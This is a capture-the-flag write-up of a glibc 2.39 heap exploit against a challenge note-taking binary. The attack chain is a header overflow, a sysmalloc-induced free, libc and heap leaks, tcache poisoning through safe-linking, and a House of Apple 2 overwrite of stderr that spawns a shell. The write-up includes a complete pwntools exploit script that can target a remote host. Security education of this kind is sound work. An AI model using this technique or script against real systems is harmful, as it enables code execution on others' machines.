---
title: Lame Notetaker 2
date: 2026-11-28
category: pwn
event: IBOH CTF 2025
standfirst: >-
  A note manager with no delete and no free. One overflowed header word turns
  glibc's own sysmalloc failure path into the free the exploit needs.
summary: IBOH CTF 2025 · sysmalloc free, tcache poison, House of Apple 2
flags: 1 of 1
---

Create, read, edit. No delete, no `free`, no format string, no stack buffer. The
only bug is that both writers ask `read` for `size + 0x10` bytes, so every note
overruns into the next chunk's header by exactly one qword of `size` and one
qword of data.

That is a small primitive, but it is aimed at the one field that matters: if the
next chunk is the top, I can lie about how much heap is left, and glibc will do
the freeing for me when the lie fails an allocation.

## checksec

<div class="table-wrap">
<table class="data">
  <caption>checksec ./notetaker</caption>
  <thead>
    <tr><th>property</th><th>value</th></tr>
  </thead>
  <tbody>
    <tr><td>arch</td><td data-v="info">amd64-64-little</td></tr>
    <tr><td>RELRO</td><td data-v="good">Full</td></tr>
    <tr><td>canary</td><td data-v="good">found</td></tr>
    <tr><td>NX</td><td data-v="good">enabled</td></tr>
    <tr><td>PIE</td><td data-v="good">enabled</td></tr>
    <tr><td>stripped</td><td data-v="info">no</td></tr>
  </tbody>
</table>
</div>

Every memory protection is on, and none of them is in the way: the corruption is
on the heap, there is no code address to hard-code, and the payload never runs as
code. All I need is one free, one libc leak and one heap leak.

## The bug

Both `create_note` and `edit_note` end with the same two instructions:

<div class="code">
  <div class="code-cap">create_note / edit_note — the read length</div>
<pre><code><span class="k">mov</span>  eax, [rbp-<span class="n">0xc</span>]     <span class="c">; sizes[idx], the *requested* size</span>
<span class="k">add</span>  eax, <span class="n">0x10</span>          <span class="c">; + 0x10</span>
<span class="k">movsxd</span> rdx, eax
<span class="k">mov</span>  rsi, [rbp-<span class="n">0x8</span>]     <span class="c">; notes[idx]</span>
<span class="k">mov</span>  edi, <span class="n">0x0</span>
<span class="k">call</span> read</code></pre>
</div>

Rebuilt, that is:

<div class="code">
  <div class="code-cap">notetaker.c, reconstructed</div>
<pre><code><span class="k">void</span> create_note(<span class="k">void</span>) {
    <span class="k">int</span> idx = get_int();
    <span class="k">if</span> (idx &lt; <span class="n">0</span> || idx &gt; <span class="n">19</span>) <span class="k">return</span>;
    <span class="k">int</span> size = get_int();
    <span class="k">char</span> *buf = malloc(size);
    <span class="k">if</span> (!buf) <span class="k">return</span>;
    notes[idx] = buf;
    sizes[idx] = size;
    read(<span class="n">0</span>, buf, size + <span class="n">0x10</span>);   <span class="c">// size, plus room for a terminator</span>
}</code></pre>
</div>

The `+ 0x10` is not a bounds error in the usual "one byte past the end" sense.
`read` takes a *count*, so it writes up to `size + 0x10` bytes, and `sizes[idx]`
stores the requested size rather than `malloc_usable_size()`. For the sizes this
exploit uses, the extra bytes land on the next chunk's `size` field and then on
the first qword of its data.

## Where the overflow lands

`request2size` rounds up to `(req + 8 + 15) & ~15`, so the chunk is `size + 8`
and the usable area is exactly `size` for aligned requests:

<div class="table-wrap">
<table class="data">
  <caption>payload offsets per request</caption>
  <thead>
    <tr><th>request</th><th>chunk</th><th>next `size` field</th></tr>
  </thead>
  <tbody>
    <tr><td>`0x18`</td><td>`0x20`</td><td>`user + 0x18`</td></tr>
    <tr><td>`0x1ce8`</td><td>`0x1cf0`</td><td>`user + 0x1ce8`</td></tr>
    <tr><td>`0x1cf8`</td><td>`0x1d00`</td><td>`user + 0x1cf8`</td></tr>
    <tr><td>`0x2d8`</td><td>`0x2e0`</td><td>`user + 0x2d8`</td></tr>
  </tbody>
</table>
</div>

So the payload shape is always `b'X' * size + p64(new_size)`: the fill ends on
the neighbour's `prev_size`, the appended qword lands on its `size`. Sending
eight more bytes reaches the neighbour's first user qword, which is how the
tcache `next` pointer gets planted later.

Corrupting an in-use chunk's size does nothing useful, because the program never
frees. Corrupting the **top** chunk's size does: `malloc` consults it on every
allocation.

## Making a free out of an allocation failure

If a request does not fit in the top chunk, `_int_malloc` gives up and calls
`sysmalloc`, which extends the brk and frees the leftovers of the old top — after
trimming `MINSIZE` (0x20) and calling `_int_free`. That is a real free, and the
program does not have to provide one.

I never defeat glibc's top-size check; I make it fail. Two numbers follow from
that:

| forged size | after `- 0x20` | lands in |
|---|---|---|
| `0xd50` (`0xd51`) | `0xd30` | unsorted bin → largebin (libc leak) |
| `0x300` (`0x301`) | `0x2e0` | `tcache[0x2c]` (poisonable) |

The low bit in `0xd51`/`0x301` is `PREV_INUSE`; clearing it trips an assert.

<div class="note">
  <b>THE 0x20</b>
  Every constant in the script is `0x20` larger than the size I actually want in the bin, because `sysmalloc` trims one `MINSIZE` before freeing.
</div>

## Forging the top chunk

<div class="code">
  <div class="code-cap">xploit.py — first forge</div>
<pre><code>create(<span class="n">0</span>, <span class="n">0x18</span>, b<span class="s">'chunk0'</span>)
edit(<span class="n">0</span>, b<span class="s">'A'</span>*<span class="n">0x18</span> + p64(<span class="n">0xd51</span>))</code></pre>
</div>

`create(0)` gives the first chunk. Its neighbour is the top, whose header sits at
`heap_base + 0x2b0`; `edit(0, …)` writes `0x18` bytes of fill (the last eight
become the top's `prev_size`, which is never read) and then `0xd51` over the top's
`size`. The heap now claims to end 0xd50 bytes after that header.

<div class="code">
  <div class="code-cap">xploit.py — force the free</div>
<pre><code>create(<span class="n">1</span>, <span class="n">0x1000</span>, b<span class="s">'chunk1'</span>)</code></pre>
</div>

A `0x1010` request cannot be served from a 0xd50 top, so `sysmalloc` extends the
brk and frees the old top as a `0xd30` chunk in the unsorted bin, with
`fd = bk = main_arena + 0x60`. The new note itself comes from the fresh region
higher up.

## Leaking libc

The freed top is sitting in the unsorted bin. `create(1, 0x1ce8)` reuses index 1
(the program only validates the index range, not whether it is occupied), and
because the request is larger than the unsorted chunk, glibc sorts it into a
largebin on the way through. Sorting writes bin pointers into the chunk.

`create(2, 0x500)` then splits that chunk and returns the front of it — with the
bin pointers still in its user data:

<div class="code">
  <div class="code-cap">xploit.py — libc leak</div>
<pre><code>edit(<span class="n">2</span>, b<span class="s">'B'</span>*<span class="n">8</span>)
read_note(<span class="n">2</span>)
leak = u64(io.recvline().strip()[-<span class="n">6</span>:].ljust(<span class="n">8</span>, b<span class="s">'\x00'</span>))
libc.address = leak - <span class="n">0x204120</span></code></pre>
</div>

The stale `bk` is `main_arena + 0x660` = `libc + 0x204120`, which is the largebin
head for this size. `read_note` uses `puts`, so it prints the eight `B`s I wrote
and then keeps going into the pointer until the first NUL — six useful bytes,
because the top two bytes of a user-space address are zero.

<div class="note">
  <b>WHY THE 8 B'S</b>
  They are not padding: `puts` needs a marker so the parse knows where the pointer starts. The overwrite also proves I control the chunk's first qword, which matters when I poison the bin.
</div>

`leak & 0xfff == 0x120` is not a sufficient sanity check. If one of the low six
bytes is NUL the line comes back short and the slice is filler; check the length
instead (8 + 6 bytes).

## Leaking the heap

Safe-linking needs the heap base, and the same chunk still holds its own header
in `fd_nextsize` (a largebin chunk that is the only one of its size points at
itself). Printing one qword further:

<div class="code">
  <div class="code-cap">xploit.py — heap leak</div>
<pre><code>edit(<span class="n">2</span>, b<span class="s">'B'</span>*<span class="n">0x10</span>)
read_note(<span class="n">2</span>)
heap_leak = u64(io.recvline().strip()[-<span class="n">6</span>:].ljust(<span class="n">8</span>, b<span class="s">'\x00'</span>))
heap_base = heap_leak - <span class="n">0x2b0</span></code></pre>
</div>

This chunk was carved from the original top, whose header is at `heap_base +
0x2b0`. Both leaks come out of one chunk in one connection, which is why the
exploit never needs a restart.

## Two more forged tops, into tcache

The first free was large, which is what produced the leak. Now I want a chunk
small enough for tcache, because tcache is the one bin I can poison without
another free.

<div class="code">
  <div class="code-cap">xploit.py — forge and free twice</div>
<pre><code>edit(<span class="n">1</span>, b<span class="s">'C'</span>*<span class="n">0x1ce8</span> + p64(<span class="n">0x301</span>))   <span class="c"># top after the 0x1ce8 note -&gt; 0x300</span>
create(<span class="n">3</span>, <span class="n">0x1cf8</span>, b<span class="s">'chunk3'</span>)        <span class="c"># too big -&gt; free -&gt; tcache[0x2c], +0x23d10</span>
edit(<span class="n">3</span>, b<span class="s">'D'</span>*<span class="n">0x1cf8</span> + p64(<span class="n">0x301</span>))   <span class="c"># next top -&gt; 0x300</span>
create(<span class="n">4</span>, <span class="n">0x2000</span>, b<span class="s">'chunk4'</span>)        <span class="c"># free -&gt; second entry, +0x44d10</span></code></pre>
</div>

Each round frees a different forged top, so tcache's double-free check
(`e->key == tcache`) never fires even though the bin receives the same size
twice.

<div class="code">
  <div class="code-cap">heap layout</div>
<pre><code>heap_base + <span class="n">0x290</span>   note <span class="n">0</span> chunk
heap_base + <span class="n">0x2b0</span>   first top (freed by the first forge)
heap_base + <span class="n">0x23d00</span> second top -&gt; tcache[<span class="n">0x2c</span>], entry +<span class="n">0x23d10</span>
heap_base + <span class="n">0x44d00</span> third top  -&gt; tcache[<span class="n">0x2c</span>], entry +<span class="n">0x44d10</span></code></pre>
</div>

tcache index for `0x2e0` is `(0x2e0 - 0x20) / 0x10 = 0x2c`, and the chain is
LIFO: `0x44d10 -> 0x23d10 -> 0`. `0x2e0` is under `tcache_max` (0x410), which is
the entire reason the forged size is `0x300`.

## Walking through safe-linking

glibc 2.39 stores the tcache `next` as `(chunk_addr >> 12) ^ target`, where
`chunk_addr` is the address of the `next` field — the user pointer of the freed
chunk. The heap leak gave me the base, so the mask is known and any target is
reachable.

<div class="code">
  <div class="code-cap">xploit.py — poison</div>
<pre><code>mangle_target = mangle(heap_base+<span class="n">0x44d00</span>+<span class="n">0x10</span>, libc.sym[<span class="s">'_IO_2_1_stderr_'</span>])
edit(<span class="n">3</span>, b<span class="s">'C'</span>*<span class="n">0x1cf8</span> + p64(<span class="n">0x2e1</span>) + p64(mangle_target))</code></pre>
</div>

`edit(3, …)` starts at the `0x1cf8` note. After `0x1cf8` bytes it lands on the
forged top's `size` at `+0x44d08`; the next qword is the tcache `next` field at
`+0x44d10`, which is exactly the entry the script mangles. The `0x2e1` keeps the
header self-consistent (the free already happened, so it is cosmetic).

`mangle(heap_base, ptr)` is misnamed in my boilerplate: the first argument is the
address of the `next` field, not the base. The call site passes `+0x44d00+0x10`,
which is that address.

## `malloc` returns `stderr`

<div class="code">
  <div class="code-cap">xploit.py — pop the poisoned entry</div>
<pre><code>create(<span class="n">5</span>, <span class="n">0x2d8</span>, b<span class="s">'chunk5'</span>)   <span class="c"># pops heap+0x44d10</span>
create(<span class="n">6</span>, <span class="n">0x2d8</span>, b<span class="s">'chunk6'</span>)   <span class="c"># pops _IO_2_1_stderr_</span></code></pre>
</div>

`0x2d8` is not magic: it is the largest request that still rounds to `0x2e0`, so
both allocations come from the bin I poisoned. The program stores `stderr` in
`notes[6]` and believes it is a note of `0x2d8` bytes, so `edit(6, …)` will write
`0x2e8` bytes over the live `_IO_FILE_plus`.

## House of Apple 2

There are no hooks left in 2.39 and vtables are validated, so the only
attacker-reachable indirect calls are in stdio. House of Apple 2 uses a real
vtable for the first call and an attacker-controlled wide vtable for the second.

<div class="table-wrap">
<table class="data">
  <caption>the forged _IO_FILE_plus</caption>
  <thead>
    <tr><th>offset</th><th>field</th><th>value</th><th>why</th></tr>
  </thead>
  <tbody>
    <tr><td>`+0x00`</td><td>`_flags`</td><td>`"  sh\0\0\0\0"`</td><td>becomes the command string</td></tr>
    <tr><td>`+0x20`</td><td>`_IO_write_base`</td><td>`0`</td><td>`write_ptr > write_base` = pending output</td></tr>
    <tr><td>`+0x28`</td><td>`_IO_write_ptr`</td><td>`1`</td><td>ditto</td></tr>
    <tr><td>`+0x68`</td><td>`_chain`</td><td>`&system`</td><td>aliases the function pointer</td></tr>
    <tr><td>`+0x88`</td><td>`_lock`</td><td>`stderr - 0x10`</td><td>writable, unused on this path</td></tr>
    <tr><td>`+0x98`</td><td>`_codecvt`</td><td>`stderr`</td><td>makes `_wide_vtable` read as `stderr`</td></tr>
    <tr><td>`+0xa0`</td><td>`_wide_data`</td><td>`stderr - 0x48`</td><td>zeroed libc data for the backup area</td></tr>
    <tr><td>`+0xc0`</td><td>`_mode`</td><td>`0`</td><td>selects the non-wide flush branch</td></tr>
    <tr><td>`+0xd8`</td><td>`vtable`</td><td>`&_IO_wfile_jumps`</td><td>a real vtable, so the check passes</td></tr>
  </tbody>
</table>
</div>

<div class="code">
  <div class="code-cap">xploit.py — build the FILE</div>
<pre><code>file = IO_FILE_plus_struct().house_of_apple2_execmd_when_exit(
    libc.sym[<span class="s">'_IO_2_1_stderr_'</span>], libc.sym[<span class="s">'_IO_wfile_jumps'</span>], libc.sym.system, <span class="s">"sh"</span>)</code></pre>
</div>

Two aliases do the work, and they are worth spelling out:

* `_wide_data = stderr - 0x48` points at libc data where the wide
  `_IO_write_base` (`+0x18`) and `_IO_buf_base` (`+0x30`) are zero, so
  `_IO_wfile_overflow` takes the "no buffer yet" branch into `_IO_wdoallocbuf`.
* `_codecvt = stderr` and `_chain = &system` mean the qword at
  `_wide_data + 0xe0` (the wide vtable) reads back as `stderr`, and
  `[stderr + 0x68]` reads back as `system`. The indirect call inside
  `_IO_wdoallocbuf` is therefore `[stderr + 0x68](stderr)` — and `stderr` starts
  with the bytes `"  sh"`. The file object is both the vtable and the command.

`edit(6, file)` writes `0xe0` bytes over `stderr`.

## Exit does the rest

No stack pivot, no second bug. The program exits normally and glibc flushes:

<div class="code">
  <div class="code-cap">trigger chain</div>
<pre><code>exit
 └─ __run_exit_handlers
     └─ _IO_cleanup
         └─ _IO_flush_all
             └─ _IO_OVERFLOW(stderr, EOF)        = [vtable+<span class="n">0x18</span>] = _IO_wfile_overflow
                 └─ _IO_wdoallocbuf(stderr)
                     └─ [stderr+<span class="n">0x68</span>](stderr)    = system(<span class="s">"  sh"</span>)</code></pre>
</div>

With `_mode = 0`, `_IO_write_base = 0` and `_IO_write_ptr = 1`, `_IO_flush_all`
sees pending output on a non-wide file and calls the overflow slot.
`_IO_wfile_jumps` is a genuine entry in `__io_vtables`, so the vtable check is
satisfied — and the call that actually grants control is the second one, taken
from `_wide_data->_wide_vtable`, which is just file data.

After the shell exits there is a `free(): invalid pointer`. `system` returns a
value that is not `-1`, so `_IO_wfile_overflow` continues into
`_IO_free_wbackup_area`, which frees the "save base" of a `_wide_data` that is
libc data rather than a heap pointer. Harmless: everything the shell was asked to
do has already run.

## Exploit

The full script, same as `xploit.py`. `GDB=1` opens it under pwndbg,
`REMOTE=1 ./xploit.py <host> <port>` points it at the service.

<div class="code">
  <div class="code-cap">xploit.py</div>
<pre><code><span class="k">from</span> pwn <span class="k">import</span> *
<span class="k">from</span> pwncli <span class="k">import</span> IO_FILE_plus_struct


<span class="k">def</span> start(argv=[], *a, **kw):
    <span class="k">if</span> args.GDB:
        <span class="k">return</span> gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    <span class="k">elif</span> args.REMOTE:
        <span class="k">return</span> remote(sys.argv[<span class="n">1</span>], sys.argv[<span class="n">2</span>], *a, **kw)
    <span class="k">else</span>:
        <span class="k">return</span> process([exe] + argv, *a, **kw)

gdbscript = <span class="s">'''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''</span>.format(**locals())

exe = <span class="s">'./notetaker_patched'</span>
elf = context.binary = ELF(exe, checksec=<span class="k">False</span>)
context.terminal = [<span class="s">'tmux'</span>, <span class="s">'splitw'</span>, <span class="s">'-h'</span>]
context.log_level = <span class="s">'info'</span>

<span class="k">def</span> logleak(name, val):  log.success(name+<span class="s">' = %#x'</span> % val)
<span class="k">def</span> loglibc(): log.success(<span class="s">'libc addr = %#x'</span> % libc.address)
<span class="k">def</span> logbase(): log.success(<span class="s">'pie addr = %#x'</span> % elf.address)
<span class="k">def</span> sa(delim,data): <span class="k">return</span> io.sendafter(delim,data)
<span class="k">def</span> sla(delim,line): <span class="k">return</span> io.sendlineafter(delim,line)
<span class="k">def</span> sl(line): <span class="k">return</span> io.sendline(line)
<span class="k">def</span> mangle(heap_base, ptr):<span class="k">return</span> (heap_base &gt;&gt; <span class="n">12</span>) ^ ptr
<span class="k">def</span> demangle(mangled_ptr, heap_base):<span class="k">return</span> (heap_base &gt;&gt; <span class="n">12</span>) ^ mangled_ptr

<span class="c"># ===========================================================</span>
<span class="c">#                    EXPLOIT GOES HERE</span>
<span class="c"># ===========================================================</span>

<span class="c"># Lib-C library</span>
libc = ELF(<span class="s">"./libc/libc.so.6"</span>)
ld = ELF(<span class="s">"./libc/ld-linux-x86-64.so.2"</span>)

<span class="c"># Helper functions</span>
<span class="k">def</span> create(idx, size, data):
    sla(b<span class="s">'&gt;&gt; '</span>, b<span class="s">'1'</span>)
    sla(b<span class="s">'&gt;&gt; '</span>, str(idx).encode())
    sla(b<span class="s">'&gt;&gt; '</span>, str(size).encode())
    sa(b<span class="s">'&gt;&gt; '</span>, data)

<span class="k">def</span> read_note(idx):
    sla(b<span class="s">'&gt;&gt; '</span>, b<span class="s">'2'</span>)
    sla(b<span class="s">'&gt;&gt; '</span>, str(idx).encode())

<span class="k">def</span> edit(idx, data):
    sla(b<span class="s">'&gt;&gt; '</span>, b<span class="s">'3'</span>)
    sla(b<span class="s">'&gt;&gt; '</span>, str(idx).encode())
    sa(b<span class="s">'&gt;&gt; '</span>, data)

io = start()

create(<span class="n">0</span>,<span class="n">0x18</span>,b<span class="s">'chunk0'</span>)
edit(<span class="n">0</span>,b<span class="s">'A'</span>*<span class="n">0x18</span> + p64(<span class="n">0xd51</span>))
create(<span class="n">1</span>,<span class="n">0x1000</span>,b<span class="s">'chunk1'</span>)
create(<span class="n">1</span>,<span class="n">0x1ce8</span>,b<span class="s">'chunk1sec'</span>)
create(<span class="n">2</span>,<span class="n">0x500</span>,b<span class="s">'chunk2'</span>)

edit(<span class="n">2</span>,b<span class="s">'B'</span>*<span class="n">8</span>)
read_note(<span class="n">2</span>)
leak = u64(io.recvline().strip()[-<span class="n">6</span>:].ljust(<span class="n">8</span>,b<span class="s">'\x00'</span>))
libc.address = leak - <span class="n">0x204120</span>
logleak(<span class="s">'leak'</span>,leak)
loglibc()
<span class="c">#</span>
edit(<span class="n">2</span>,b<span class="s">'B'</span>*<span class="n">0x10</span>)
read_note(<span class="n">2</span>)
heap_leak = u64(io.recvline().strip()[-<span class="n">6</span>:].ljust(<span class="n">8</span>,b<span class="s">'\x00'</span>)) 
heap_base = heap_leak - <span class="n">0x2b0</span>
logleak(<span class="s">'heap leak'</span>,heap_leak)
logleak(<span class="s">'heap base'</span>,heap_base)
<span class="c">#</span>
edit(<span class="n">1</span>,b<span class="s">'C'</span>*<span class="n">0x1ce8</span> + p64(<span class="n">0x301</span>))
create(<span class="n">3</span>,<span class="n">0x1cf8</span>,b<span class="s">'chunk3'</span>)
edit(<span class="n">3</span>,b<span class="s">'D'</span>*<span class="n">0x1cf8</span> + p64(<span class="n">0x301</span>))
create(<span class="n">4</span>,<span class="n">0x2000</span>,b<span class="s">'chunk4'</span>)
<span class="c">#</span>
file = IO_FILE_plus_struct().house_of_apple2_execmd_when_exit(libc.sym[<span class="s">'_IO_2_1_stderr_'</span>], libc.sym._IO_wfile_jumps, libc.sym.system, <span class="s">"sh"</span>)
print(file)
<span class="c">#</span>
mangle_target = mangle(heap_base+<span class="n">0x44d00</span>+<span class="n">0x10</span>,libc.sym[<span class="s">'_IO_2_1_stderr_'</span>])
edit(<span class="n">3</span>,b<span class="s">'C'</span>*<span class="n">0x1cf8</span> + p64(<span class="n">0x2e1</span>) + p64(mangle_target))
create(<span class="n">5</span>,<span class="n">0x2d8</span>,b<span class="s">'chunk5'</span>)
create(<span class="n">6</span>,<span class="n">0x2d8</span>,b<span class="s">'chunk6'</span>)
edit(<span class="n">6</span>,file)
sl(b<span class="s">'4'</span>)


io.interactive()</code></pre>
</div>

It targets `./notetaker_patched`, which is not a fixed build: the code sections
and Build ID are byte-identical to `notetaker`. It only swaps `PT_INTERP` and
adds a RUNPATH so the binary loads the provided `libc.so.6`
(`2.39-0ubuntu8.6`) instead of the host's `2.39-0ubuntu8.12`. Every offset in the
script — `0x204120`, `0x2044e0`, `0x202228`, `0x58750` — is a symbol offset in
that libc, so the patched copy is what makes a local run match the remote.

Two leftovers: `offset = 72` is unused boilerplate, and `ld` is only loaded
because I needed it while checking the runtime.

## What I took away

* **A too-small top size is a free primitive.** I did not defeat the top-size
  check, I made it fail, so `sysmalloc` trimmed and freed the old top. With no
  delete in the program, that was the only way into a bin.
* **Read the trim.** `MINSIZE` is why the freed sizes are `0xd30` and `0x2e0`,
  and why every constant is `0x20` larger than the size I want in the bin.
* **One split largebin chunk leaks twice.** `bk` gives libc, `fd_nextsize` gives
  the heap, in the same session.
* **Safe-linking is a key, not a wall.** The mask is the address of the pointer
  being protected, so the heap leak is all it takes.
* **The second indirect call is the interesting one.** `_IO_wfile_jumps` passes
  the vtable check; the call that runs comes from `_wide_data->_wide_vtable`,
  which is file data I control.
* **Check the length of every leaked line.** `puts` stops at the first NUL, and
  a short line still looks plausible if you only check the low bits.
